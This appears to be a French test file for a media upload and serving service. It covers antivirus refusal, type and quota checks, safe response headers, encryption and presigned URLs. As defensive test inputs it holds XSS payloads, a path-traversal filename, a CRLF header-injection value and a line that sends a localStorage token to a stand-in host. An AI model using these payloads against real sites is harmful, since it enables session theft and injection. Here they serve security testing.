/**
 * T2-08 — dépôt, service, chiffrement applicatif et URL présignées (DAT-10, DAT-11, DAT-12, DAT-14), sans
 * Garage : le dépôt est un faux qui COMPTE ses écritures, pour prouver qu'un envoi refusé ne l'atteint jamais.
 * La preuve sur Garage réel est dans tests/grappe/objets.test.ts.
 */
import { randomBytes } from 'node:crypto';
import { describe, expect, it } from 'vitest';
import { analyseurAbsent, analyserOuRefuser, type AnalyseurAntivirus } from '../../apps/api/src/domaine/antivirus.js';
import { chiffrerObjet, dechiffrerObjet, estChiffre } from '../../apps/api/src/domaine/chiffrement-objets.js';
import {
  configurationCycleDeVie,
  joursDeLaRegle,
  PREFIXE_TEMPORAIRE,
} from '../../apps/api/src/domaine/cycle-de-vie.js';
import { deposerMedia, lireMedia, type DepotObjets } from '../../apps/api/src/domaine/depot-medias.js';
import type { Limites } from '../../apps/api/src/domaine/medias.js';
import {
  demanderEnvoi,
  planParties,
  promouvoir,
  taillePartieAttendue,
  TAILLE_PARTIE_MIN,
} from '../../apps/api/src/domaine/envoi-presigne.js';
import { registreMemoire } from './registre-memoire.js';
import { AFFICHAGE_INTEGRE, entetesDeService, nomSur, servirMedia } from '../../apps/api/src/domaine/service-medias.js';
import { contenuActif } from '../../apps/api/src/domaine/medias.js';
import {
  EXPIRATION_PRESIGNEE_MAX_S,
  urlPresignee,
  type DemandePresignee,
} from '../../apps/api/src/domaine/urls-presignees.js';

const JPEG = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3]);
const limites: Limites = {
  fichierOctets: 1024,
  applicationUtiliseOctets: 0,
  applicationOctets: 10_240,
  locataireUtiliseOctets: 0,
  locataireOctets: 102_400,
};
const faux = (): DepotObjets & { ecritures: Map<string, Uint8Array> } => {
  const ecritures = new Map<string, Uint8Array>();
  return {
    ecritures,
    deposer: (c, o) => {
      ecritures.set(c, o);
      return Promise.resolve();
    },
    lire: (c) => Promise.resolve(ecritures.get(c) ?? null),
  };
};
const sain: AnalyseurAntivirus = { analyser: () => Promise.resolve({ etat: 'sain' }) };
const EICAR_SIM: AnalyseurAntivirus = {
  analyser: () => Promise.resolve({ etat: 'infecte', signature: 'Eicar-Test-Signature' }),
};

describe('DAT-11 — les contrôles s’appliquent AU DÉPÔT : un envoi refusé n’atteint jamais l’écriture', () => {
  const cas: [string, Uint8Array, string, Partial<Limites>][] = [
    ['exécutable déclaré image', new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2]), 'image/png', {}],
    ['type déclaré faux', JPEG, 'image/png', {}],
    ['fichier trop grand', JPEG, 'image/jpeg', { fichierOctets: 3 }],
    ['quota application', JPEG, 'image/jpeg', { applicationUtiliseOctets: 10_240 }],
    ['quota locataire', JPEG, 'image/jpeg', { locataireUtiliseOctets: 102_400 }],
  ];
  for (const [nom, octets, type, l] of cas)
    it(`DAT-11 : ${nom} — refusé, aucune écriture`, async () => {
      const depot = faux();
      const r = await deposerMedia({
        depot,
        analyseur: sain,
        cle: 'a/b',
        octets,
        typeDeclare: type,
        limites: { ...limites, ...l },
      });
      expect(r).toHaveProperty('refus');
      expect(depot.ecritures.size).toBe(0);
    });

  it('DAT-11 : un fichier conforme et sain est écrit', async () => {
    const depot = faux();
    const r = await deposerMedia({
      depot,
      analyseur: sain,
      cle: 'a/b',
      octets: JPEG,
      typeDeclare: 'image/jpeg',
      limites,
    });
    expect(r).toEqual({ type: 'image/jpeg', chiffre: false });
    expect(depot.ecritures.get('a/b')).toEqual(JPEG);
  });

  it('DAT-11 : un fichier infecté est refusé, aucune écriture', async () => {
    const depot = faux();
    const r = await deposerMedia({
      depot,
      analyseur: EICAR_SIM,
      cle: 'a/b',
      octets: JPEG,
      typeDeclare: 'image/jpeg',
      limites,
    });
    expect(r).toEqual({ refus: { code: 'VIRUS', signature: 'Eicar-Test-Signature' } });
    expect(depot.ecritures.size).toBe(0);
  });

  it('DAT-11 : analyseur absent, en panne ou hors contrat — REFUS par défaut, jamais « sain »', async () => {
    const en_panne: AnalyseurAntivirus = { analyser: () => Promise.reject(new Error('clamd mort')) };
    const hors_contrat = { analyser: () => Promise.resolve({ etat: 'peut-etre' }) } as unknown as AnalyseurAntivirus;
    for (const analyseur of [undefined, analyseurAbsent, en_panne, hors_contrat]) {
      const depot = faux();
      const r = await deposerMedia({ depot, analyseur, cle: 'a/b', octets: JPEG, typeDeclare: 'image/jpeg', limites });
      expect(r).toMatchObject({ refus: { code: 'ANALYSE_INDISPONIBLE' } });
      expect(depot.ecritures.size).toBe(0);
    }
    expect((await analyserOuRefuser(en_panne, JPEG)).etat).toBe('indisponible');
  });
});

describe('DAT-11 — les fichiers reçus ne sont jamais exécutés : le service impose type sûr, attachment, nosniff', () => {
  it('DAT-11 : en-têtes de service d’un fichier ordinaire', () => {
    const h = entetesDeService(JPEG, 'image/jpeg', 'photo.jpg');
    expect(h['Content-Type']).toBe('image/jpeg');
    expect(h['Content-Disposition']).toMatch(/^attachment; filename="photo\.jpg"/);
    expect(h['X-Content-Type-Options']).toBe('nosniff');
    expect(h['Content-Security-Policy']).toContain('sandbox');
  });

  it('DAT-11 : un type stocké falsifié (HTML, SVG, JS) ou démenti par les octets est servi en octet-stream', () => {
    const html = new TextEncoder().encode('<script>alert(1)</script>');
    for (const t of ['text/html', 'image/svg+xml', 'application/javascript', 'application/xhtml+xml'])
      expect(entetesDeService(html, t)['Content-Type'], t).toBe('application/octet-stream');
    // Type admis mais octets d'un autre type : servi en octet-stream, jamais sous le type annoncé.
    expect(entetesDeService(html, 'image/png')['Content-Type']).toBe('application/octet-stream');
    // Dans tous les cas : attachment et nosniff.
    const h = entetesDeService(html, 'text/html');
    expect(h['Content-Disposition']).toMatch(/^attachment/);
    expect(h['X-Content-Type-Options']).toBe('nosniff');
  });

  it('DAT-11 : le nom proposé ne peut ni sortir du dossier ni injecter d’en-tête', () => {
    expect(nomSur('../../etc/passwd')).not.toMatch(/[/\\]/);
    expect(nomSur('a"\r\nSet-Cookie: x=1')).not.toMatch(/["\r\n]/);
    expect(nomSur(undefined)).toBe('fichier');
    const h = entetesDeService(JPEG, 'image/jpeg', 'a"\r\nX: y');
    expect(h['Content-Disposition']).not.toMatch(/[\r\n]/);
  });
});

describe('DAT-14 — chiffrement applicatif des données sensibles', () => {
  it('DAT-14 : aller-retour ; le stocké ne contient pas le clair et porte l’identité de l’objet', async () => {
    const cle = randomBytes(32);
    const depot = faux();
    const clair = new TextEncoder().encode('numéro de dossier confidentiel 4242');
    const r = await deposerMedia({
      depot,
      analyseur: sain,
      cle: 'c/doc.txt',
      octets: clair,
      typeDeclare: 'text/plain',
      limites,
      cleChiffrement: cle,
    });
    expect(r).toEqual({ type: 'text/plain', chiffre: true });
    const stocke = depot.ecritures.get('c/doc.txt') ?? new Uint8Array();
    expect(estChiffre(stocke)).toBe(true);
    expect(Buffer.from(stocke).includes(Buffer.from('confidentiel'))).toBe(false);
    expect(await lireMedia(depot, 'c/doc.txt', cle)).toEqual(clair);
  });

  it('DAT-14 : mauvaise clé, octet altéré, objet déplacé sous un autre nom : refusés', () => {
    const cle = randomBytes(32);
    const c = chiffrerObjet(new Uint8Array([1, 2, 3, 4]), cle, 'c/a');
    expect(() => dechiffrerObjet(c, randomBytes(32), 'c/a')).toThrow();
    expect(() => dechiffrerObjet(c, cle, 'c/autre')).toThrow();
    const alt = Uint8Array.from(c);
    alt[alt.length - 20] = (alt[alt.length - 20] ?? 0) ^ 1;
    expect(() => dechiffrerObjet(alt, cle, 'c/a')).toThrow();
    expect(() => chiffrerObjet(new Uint8Array(1), new Uint8Array(16), 'x')).toThrow(RangeError);
    // Deux chiffrements du même clair ne donnent pas les mêmes octets (nonce aléatoire).
    expect(
      Buffer.from(chiffrerObjet(new Uint8Array([9]), cle, 'x')).equals(
        Buffer.from(chiffrerObjet(new Uint8Array([9]), cle, 'x')),
      ),
    ).toBe(false);
  });
});

describe('DAT-10 — URL présignées : durée plafonnée par le code', () => {
  const base: DemandePresignee = {
    methode: 'PUT',
    base: 'http://10.0.0.1:3900',
    compartiment: 'c-app',
    cle: 'dossier/photo été.jpg',
    region: 'souverain',
    acces: { id: 'GKexemple', secret: 'secret-d-essai' },
    maintenant: new Date('2026-12-07T10:00:00Z'),
  };
  it('DAT-10 : structure SigV4, déterministe, durée par défaut courte', () => {
    const u = new URL(urlPresignee(base));
    expect(u.pathname).toBe('/c-app/dossier/photo%20%C3%A9t%C3%A9.jpg');
    expect(u.searchParams.get('X-Amz-Algorithm')).toBe('AWS4-HMAC-SHA256');
    expect(u.searchParams.get('X-Amz-Credential')).toBe('GKexemple/20261207/souverain/s3/aws4_request');
    expect(u.searchParams.get('X-Amz-Date')).toBe('20261207T100000Z');
    expect(u.searchParams.get('X-Amz-Expires')).toBe('300');
    expect(u.searchParams.get('X-Amz-SignedHeaders')).toBe('host');
    expect(u.searchParams.get('X-Amz-Signature')).toMatch(/^[0-9a-f]{64}$/);
    expect(urlPresignee(base)).toBe(urlPresignee(base));
    // La méthode, la clé d'objet et le secret changent la signature.
    const sig = (d: DemandePresignee): string => new URL(urlPresignee(d)).searchParams.get('X-Amz-Signature') ?? '';
    expect(sig({ ...base, methode: 'GET' })).not.toBe(sig(base));
    expect(sig({ ...base, cle: 'autre' })).not.toBe(sig(base));
    expect(sig({ ...base, acces: { id: 'GKexemple', secret: 'autre' } })).not.toBe(sig(base));
  });

  it('DAT-10 : le plafond est appliqué par le code — au-delà, ou invalide, refus', () => {
    expect(
      new URL(urlPresignee({ ...base, expireS: EXPIRATION_PRESIGNEE_MAX_S })).searchParams.get('X-Amz-Expires'),
    ).toBe(String(EXPIRATION_PRESIGNEE_MAX_S));
    for (const e of [EXPIRATION_PRESIGNEE_MAX_S + 1, 0, -5, 1.5, Number.NaN, 604_800])
      expect(() => urlPresignee({ ...base, expireS: e }), String(e)).toThrow(RangeError);
    expect(() => urlPresignee({ ...base, compartiment: '' })).toThrow(RangeError);
    // Cle vide : opération sur le compartiment.
    expect(new URL(urlPresignee({ ...base, cle: '', parametres: { lifecycle: '' } })).pathname).toBe('/c-app');
  });
});

describe('DAT-12 — règle de cycle de vie', () => {
  it('DAT-12 : abandon des envois inachevés et expiration du préfixe temporaire, au jour près', () => {
    expect(joursDeLaRegle(24)).toBe(1);
    expect(joursDeLaRegle(25)).toBe(2);
    expect(joursDeLaRegle(1)).toBe(1);
    const x = configurationCycleDeVie();
    expect(x).toContain('<DaysAfterInitiation>1</DaysAfterInitiation>');
    expect(x).toContain(`<Prefix>${PREFIXE_TEMPORAIRE}</Prefix>`);
    expect(x).toContain('<Expiration><Days>1</Days></Expiration>');
  });
});

/* ---------------- correctifs après refus : contenu actif, quarantaine, quota réservé ---------------- */
const enc = (s: string): Uint8Array => new TextEncoder().encode(s);

describe('DAT-11 — HTML, SVG et JavaScript ne passent pas pour du texte brut', () => {
  const actifs: [string, string][] = [
    ['HTML', '<!DOCTYPE html><html><body>x</body></html>'],
    ['HTML nu', '  <script>alert(1)</script>'],
    ['SVG', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'],
    ['XML', '<?xml version="1.0"?><a/>'],
    ['gestionnaire inline', '<p onclick="x()">a</p>'],
    ['JS const', 'const a = 1;\nconsole.log(a)'],
    ['JS function', 'function f() { return 1 }'],
    ['JS import', "import x from './y.js'"],
    ['JS flèche', 'x.map((a) => { return a })'],
    ['JS document', 'document.cookie'],
  ];
  for (const [nom, texte] of actifs)
    it(`DAT-11 : ${nom} déclaré text/plain — refusé, aucune écriture ; servi en octet-stream si déjà stocké`, async () => {
      const depot = faux();
      const r = await deposerMedia({
        depot,
        analyseur: sain,
        cle: 'a/x.txt',
        octets: enc(texte),
        typeDeclare: 'text/plain',
        limites,
      });
      expect(r).toMatchObject({ refus: { code: 'CONTENU_ACTIF' } });
      expect(depot.ecritures.size).toBe(0);
      const e = entetesDeService(enc(texte), 'text/plain');
      expect(e['Content-Type']).toBe('application/octet-stream');
      expect(e['Content-Disposition']).toMatch(/^attachment/);
    });
  it('DAT-11 : un texte ordinaire reste admis (pas de faux positif sur la prose)', async () => {
    const depot = faux();
    const r = await deposerMedia({
      depot,
      analyseur: sain,
      cle: 'a/n.txt',
      octets: enc('Let me know: 3 < 5 et le prix est > 2.\nLa fonction du sel est de saler.'),
      typeDeclare: 'text/plain',
      limites,
    });
    expect(r).toEqual({ type: 'text/plain', chiffre: false });
  });
});

describe('DAT-10/DAT-11 — URL présignée : type et taille signés', () => {
  const base = {
    methode: 'PUT',
    base: 'http://10.0.0.1:3900',
    compartiment: 'q',
    cle: 'q/x',
    region: 'souverain',
    acces: { id: 'GKtest', secret: 'a'.repeat(64) },
    maintenant: new Date('2026-12-07T10:15:00Z'),
  } as const;
  it('DAT-11 : content-length et content-type figurent dans SignedHeaders ; toute valeur change la signature', () => {
    const a = urlPresignee({ ...base, entetes: { 'content-type': 'image/png', 'content-length': '10' } });
    expect(new URL(a).searchParams.get('X-Amz-SignedHeaders')).toBe('content-length;content-type;host');
    const sig = (u: string): string => new URL(u).searchParams.get('X-Amz-Signature') ?? '';
    const b = urlPresignee({ ...base, entetes: { 'content-type': 'image/png', 'content-length': '11' } });
    const c = urlPresignee({ ...base, entetes: { 'content-type': 'image/gif', 'content-length': '10' } });
    expect(new Set([sig(a), sig(b), sig(c), sig(urlPresignee(base))]).size).toBe(4);
    expect(new URL(urlPresignee(base)).searchParams.get('X-Amz-SignedHeaders')).toBe('host');
    expect(() => urlPresignee({ ...base, entetes: { 'x-amz-acl': 'public-read' } })).toThrow(RangeError);
  });
});

describe('DAT-11/DAT-12 — envoi présigné : quarantaine, contrôle serveur, promotion', () => {
  const registre = (plafond = 10_000) => registreMemoire(plafond);
  const depot = () => {
    const m = new Map<string, Uint8Array>();
    return {
      m,
      deposer: (c: string, o: Uint8Array) => {
        m.set(c, o);
        return Promise.resolve();
      },
      lire: (c: string) => Promise.resolve(m.get(c) ?? null),
      taille: (c: string) => Promise.resolve(m.get(c)?.length ?? null),
      supprimer: (c: string) => {
        m.delete(c);
        return Promise.resolve();
      },
    };
  };
  const acces = {
    base: 'http://10.0.0.1:3900',
    region: 'souverain',
    compartimentQuarantaine: 'q-app',
    cleQuarantaine: { id: 'GKq', secret: 'b'.repeat(64) },
  };
  const demande = (reg: ReturnType<typeof registre>, o: { taille?: number; type?: string } = {}) =>
    demanderEnvoi({
      registre: reg,
      acces,
      locataire: 'loc',
      application: 'app',
      cle: 'media/x.png',
      typeDeclare: o.type ?? 'image/png',
      taille: o.taille ?? 100,
      fichierOctets: 1000,
      plafonds: { application: 10_000, locataire: 10_000 },
    });
  const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3]);

  it('DAT-11 : l’URL vise la quarantaine, signe type et taille ; trop grand ou type inconnu : aucune URL, aucune réservation', async () => {
    const reg = registre();
    const e = await demande(reg, { taille: 100 });
    if ('refus' in e) throw new Error('refus inattendu');
    const u = new URL(e.url ?? '');
    expect(u.pathname).toBe(`/q-app/q/${e.reservation}`);
    expect(u.searchParams.get('X-Amz-SignedHeaders')).toBe('content-length;content-type;host');
    expect(reg.total()).toBe(100);
    expect(await demande(reg, { taille: 1001 })).toMatchObject({ refus: { code: 'FICHIER_TROP_GRAND' } });
    expect(await demande(reg, { type: 'text/html' })).toMatchObject({ refus: { code: 'TYPE_NON_ADMIS_DECLARE' } });
    expect(await demande(reg, { type: 'application/x-elf' })).toMatchObject({
      refus: { code: 'TYPE_NON_ADMIS_DECLARE' },
    });
    expect(reg.total()).toBe(100);
  });

  it('DAT-12 : le quota est réservé côté serveur ; au-delà, refus sans URL', async () => {
    const reg = registre(250);
    expect('url' in (await demande(reg, { taille: 100 }))).toBe(true);
    expect('url' in (await demande(reg, { taille: 100 }))).toBe(true);
    expect(await demande(reg, { taille: 100 })).toMatchObject({ refus: { code: 'QUOTA_LOCATAIRE' } });
  });

  const promo = (
    reg: ReturnType<typeof registre>,
    q: ReturnType<typeof depot>,
    s: ReturnType<typeof depot>,
    r: string,
    extra = {},
  ) =>
    promouvoir({
      registre: reg,
      quarantaine: q,
      servi: s,
      analyseur: sain,
      locataire: 'loc',
      application: 'app',
      reservation: r,
      fichierOctets: 1000,
      ...extra,
    });

  it('DAT-11 : ELF déclaré image/png déposé en quarantaine — refusé, supprimé, quota rendu, trace, rien servi', async () => {
    const reg = registre();
    const e = await demande(reg);
    if ('refus' in e) throw new Error('refus');
    const q = depot();
    const s = depot();
    q.m.set(e.cleQuarantaine, new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0, 0]));
    const evts: string[] = [];
    const r = await promo(reg, q, s, e.reservation, { journal: (x: { evenement: string }) => evts.push(x.evenement) });
    expect(r).toMatchObject({ refus: { code: 'TYPE_EXECUTABLE' } });
    expect(q.m.size).toBe(0);
    expect(s.m.size).toBe(0);
    expect(reg.total()).toBe(0);
    expect(evts).toEqual(['ENVOI_REFUSE']);
  });

  it('DAT-11/DAT-12 : infecté, trop gros pour sa réservation, absent : refusés ; sain : promu, usage confirmé à la taille réelle', async () => {
    const reg = registre();
    const q = depot();
    const s = depot();
    const nouveau = async (o: Uint8Array | null) => {
      const e = await demande(reg);
      if ('refus' in e) throw new Error('refus');
      if (o) q.m.set(e.cleQuarantaine, o);
      return e.reservation;
    };
    const virus: AnalyseurAntivirus = { analyser: () => Promise.resolve({ etat: 'infecte', signature: 'X' }) };
    expect(await promo(reg, q, s, await nouveau(PNG), { analyseur: virus })).toMatchObject({
      refus: { code: 'VIRUS' },
    });
    expect(await promo(reg, q, s, await nouveau(new Uint8Array(101).fill(1)))).toMatchObject({
      refus: { code: 'TAILLE_DEPASSEE' },
    });
    expect(await promo(reg, q, s, await nouveau(null))).toMatchObject({ refus: { code: 'ABSENT' } });
    expect(await promo(reg, q, s, await nouveau(PNG), { analyseur: undefined })).toMatchObject({
      refus: { code: 'ANALYSE_INDISPONIBLE' },
    });
    expect(s.m.size).toBe(0);
    expect(reg.total()).toBe(0);
    const ok = await nouveau(PNG);
    expect(await promo(reg, q, s, ok)).toEqual({ type: 'image/png', chiffre: false });
    expect(s.m.get('media/x.png')).toEqual(PNG);
    expect(q.m.size).toBe(0);
    expect(reg.total()).toBe(PNG.length);
    // Rejouée (URL PUT encore valable : l'objet est redéposé en quarantaine), la promotion ne se refait pas : le
    // résultat existant est rendu, la quarantaine est vidée, l'objet servi et le quota ne bougent pas (voir aussi
    // les essais DAT-11 « promotion idempotente »).
    q.m.set(`q/${ok}`, PNG);
    expect(await promo(reg, q, s, ok)).toEqual({ type: 'image/png', chiffre: false });
    expect(s.m.get('media/x.png')).toEqual(PNG);
    expect(q.m.size).toBe(0);
    expect(reg.total()).toBe(PNG.length);
  });

  it('DAT-14 : sensible sans clé du coffre — refus, jamais écrit en clair ; avec clé — chiffré', async () => {
    const reg = registre();
    const q = depot();
    const s = depot();
    const e1 = await demande(reg);
    if ('refus' in e1) throw new Error('refus');
    q.m.set(e1.cleQuarantaine, PNG);
    expect(await promo(reg, q, s, e1.reservation, { sensible: true })).toMatchObject({
      refus: { code: 'CLE_ABSENTE' },
    });
    expect(s.m.size).toBe(0);
    const e2 = await demande(reg);
    if ('refus' in e2) throw new Error('refus');
    q.m.set(e2.cleQuarantaine, PNG);
    const cle = randomBytes(32);
    const r = await promo(reg, q, s, e2.reservation, { sensible: true, cleDonnees: () => Promise.resolve(cle) });
    expect(r).toEqual({ type: 'image/png', chiffre: true });
    expect(estChiffre(s.m.get('media/x.png') ?? new Uint8Array())).toBe(true);
  });
});

describe('DAT-11 — chemin réel de service : servirMedia applique les en-têtes', () => {
  it('DAT-11 : attachment, nosniff, sandbox ; objet absent : 404 ; déchiffré si sensible', async () => {
    const depot = faux();
    depot.ecritures.set('a/p.png', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    const r = await servirMedia({ depot, cle: 'a/p.png', typeStocke: 'image/png', nomFichier: 'p.png' });
    expect(r.statut).toBe(200);
    if (r.statut === 200) {
      expect(r.entetes['Content-Disposition']).toMatch(/^attachment/);
      expect(r.entetes['X-Content-Type-Options']).toBe('nosniff');
      expect(r.entetes['Content-Security-Policy']).toContain('sandbox');
    }
    expect(await servirMedia({ depot, cle: 'absent', typeStocke: 'image/png' })).toEqual({ statut: 404 });
  });
});

describe('DAT-10 et DAT-12 — parties d’un envoi fractionné bornées par la réservation', () => {
  const acces = {
    base: 'http://10.0.0.1:3900',
    region: 'souverain',
    compartimentQuarantaine: 'q-app',
    cleQuarantaine: { id: 'GKq', secret: 'b'.repeat(64) },
  };
  const fractionne = async (taille: number) => {
    const e = await demanderEnvoi({
      registre: registreMemoire(),
      acces,
      locataire: 'loc',
      application: 'app',
      cle: 'media/x.png',
      typeDeclare: 'image/png',
      taille,
      fichierOctets: 100 * 1024 ** 3,
      plafonds: { application: 100 * 1024 ** 3, locataire: 100 * 1024 ** 3 },
      fractionne: true,
    });
    if ('refus' in e || !e.fractionne) throw new Error('refus');
    return e.fractionne;
  };

  it('DAT-12 : une partie n’est signée ni pour un numéro hors réservation, ni pour une taille autre que celle imposée', async () => {
    const f = await fractionne(100);
    expect(f.plan).toEqual({ taillePartie: TAILLE_PARTIE_MIN, nombre: 1 });
    // Réservation de 100 octets : partie 10000 de 5 Gio, partie 2, partie 0, partie fractionnaire, taille 101 : refusées.
    expect(() => f.partie('ID', 10000, 5 * 1024 ** 3)).toThrow(RangeError);
    expect(() => f.partie('ID', 2, 100)).toThrow(RangeError);
    expect(() => f.partie('ID', 0, 100)).toThrow(RangeError);
    expect(() => f.partie('ID', 1.5, 100)).toThrow(RangeError);
    expect(() => f.partie('ID', 1, 101)).toThrow(RangeError);
    expect(() => f.partie('ID', 1, 6 * 1024 * 1024)).toThrow(RangeError);
    // Témoin : la partie conforme est signée avec SA longueur.
    const u = new URL(f.partie('ID', 1, 100));
    expect(u.searchParams.get('partNumber')).toBe('1');
    expect(u.searchParams.get('X-Amz-SignedHeaders')).toBe('content-length;host');
  });

  it('DAT-12 : la somme des parties imposées vaut exactement la taille réservée, jusqu’à 10 000 parties', async () => {
    const Mio = 1024 * 1024;
    for (const taille of [1, 5 * Mio, 5 * Mio + 1, 12 * Mio + 345, 80 * 1024 * Mio + 7]) {
      const p = planParties(taille);
      let somme = 0;
      for (let n = 1; n <= p.nombre; n++) somme += taillePartieAttendue(taille, n);
      expect(somme, String(taille)).toBe(taille);
      expect(p.nombre).toBeLessThanOrEqual(10_000);
      expect(() => taillePartieAttendue(taille, p.nombre + 1)).toThrow(RangeError);
    }
    const f = await fractionne(12 * Mio + 345);
    expect(f.plan.nombre).toBe(3);
    expect(() => f.partie('ID', 1, 5 * Mio)).not.toThrow();
    expect(() => f.partie('ID', 2, 5 * Mio)).not.toThrow();
    expect(() => f.partie('ID', 3, 2 * Mio + 345)).not.toThrow();
    expect(() => f.partie('ID', 3, 5 * Mio)).toThrow(RangeError);
  });
});

describe('DAT-11 — la défense est le service : liste blanche d’affichage intégré, contournements de l’heuristique inertes', () => {
  const echantillons: [string, Uint8Array][] = [
    ['image/jpeg', JPEG],
    ['image/png', new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1])],
    ['image/gif', new Uint8Array([0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 1])],
    ['image/webp', new Uint8Array([0x52, 0x49, 0x46, 0x46, 0, 0, 0, 0, 0x57, 0x45, 0x42, 0x50, 1])],
    ['application/pdf', new Uint8Array([0x25, 0x50, 0x44, 0x46, 0x2d, 0x31])],
    ['video/mp4', new Uint8Array([0, 0, 0, 0x18, 0x66, 0x74, 0x79, 0x70, 1])],
    ['video/webm', new Uint8Array([0x1a, 0x45, 0xdf, 0xa3, 1])],
    ['text/plain', enc('bonjour')],
  ];

  it('DAT-11 : « inline » seulement pour la liste blanche d’images raster ; tout le reste en attachment, même si l’appelant demande l’affichage', () => {
    expect([...AFFICHAGE_INTEGRE].sort()).toEqual(['image/gif', 'image/jpeg', 'image/png', 'image/webp']);
    for (const [type, octets] of echantillons) {
      const h = entetesDeService(octets, type, 'f', true);
      expect(h['Content-Disposition'], type).toMatch(AFFICHAGE_INTEGRE.has(type) ? /^inline;/ : /^attachment;/);
      expect(h['X-Content-Type-Options'], type).toBe('nosniff');
      expect(h['Content-Security-Policy'], type).toContain('sandbox');
      // Sans demande d'affichage : toujours attachment.
      expect(entetesDeService(octets, type, 'f')['Content-Disposition'], type).toMatch(/^attachment;/);
    }
  });

  it('DAT-11 : un type stocké falsifié (SVG, HTML) ou démenti par les octets n’est jamais servi inline, même demandé', () => {
    const png = echantillons[1]?.[1] ?? new Uint8Array();
    for (const type of ['image/svg+xml', 'text/html', 'application/xhtml+xml', 'image/x-icon'])
      expect(entetesDeService(png, type, 'f', true)['Content-Disposition'], type).toMatch(/^attachment;/);
    // Type « image/png » mais octets de texte : démenti par les octets.
    const h = entetesDeService(enc('<svg onload=alert(1)>'), 'image/png', 'f', true);
    expect(h['Content-Type']).toBe('application/octet-stream');
    expect(h['Content-Disposition']).toMatch(/^attachment;/);
  });

  const contournements = [
    'alert(1)',
    'fetch("//x.example/"+localStorage.t)',
    'location="//x.example"',
    '<a href="java&#x73;cript:alert(1)">x</a>',
    'self["ale"+"rt"](1)',
    '<base href="//x.example/">',
  ];
  for (const texte of contournements)
    it(`DAT-11 : « ${texte} » passe l’heuristique (réduction de surface seulement) mais est servi inerte : text/plain ou octet-stream, attachment, nosniff, sandbox`, () => {
      // L'heuristique n'est PAS la défense : certains contournements sont reconnus, d'autres non ; seul le service compte.
      void contenuActif(enc(texte));
      const h = entetesDeService(enc(texte), 'text/plain', 'n.txt', true);
      expect(['text/plain; charset=utf-8', 'application/octet-stream']).toContain(h['Content-Type']);
      expect(h['Content-Disposition']).toMatch(/^attachment;/);
      expect(h['X-Content-Type-Options']).toBe('nosniff');
      expect(h['Content-Security-Policy']).toBe("default-src 'none'; sandbox");
    });
});
